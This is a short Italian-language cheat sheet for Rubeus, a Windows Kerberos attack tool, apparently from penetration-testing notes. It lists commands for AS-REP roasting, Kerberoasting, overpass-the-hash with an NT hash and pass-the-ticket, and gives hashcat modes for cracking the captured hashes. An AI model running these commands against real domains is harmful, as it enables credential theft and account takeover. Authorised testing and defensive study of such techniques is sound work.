# Rubeus — Attacchi Kerberos da Windows

⚠️ **Tool Windows-only** (C#): delivery sul target. Suite completa per Kerberos: AS-REP roasting, Kerberoasting, ticket injection, delegation.

## Uso (sul target)

```cmd
:: Trova e roasta account con pre-auth disabilitata (AS-REP Roasting)
Rubeus.exe asreproast

:: Kerberoasting: richiedi TGS crackabili degli account con SPN
Rubeus.exe kerberoast

:: Richiedi un TGT con NT hash (Overpass-the-Hash)
Rubeus.exe asktgt /user:utente /rc4:NT_HASH

:: Importa un ticket (Pass-the-Ticket)
Rubeus.exe ptt /ticket:ticket.kirbi
```
Gli hash AS-REP si craccano con `hashcat -m 18200`, i TGS con `-m 13100`.

> Fonte: https://github.com/GhostPack/Rubeus
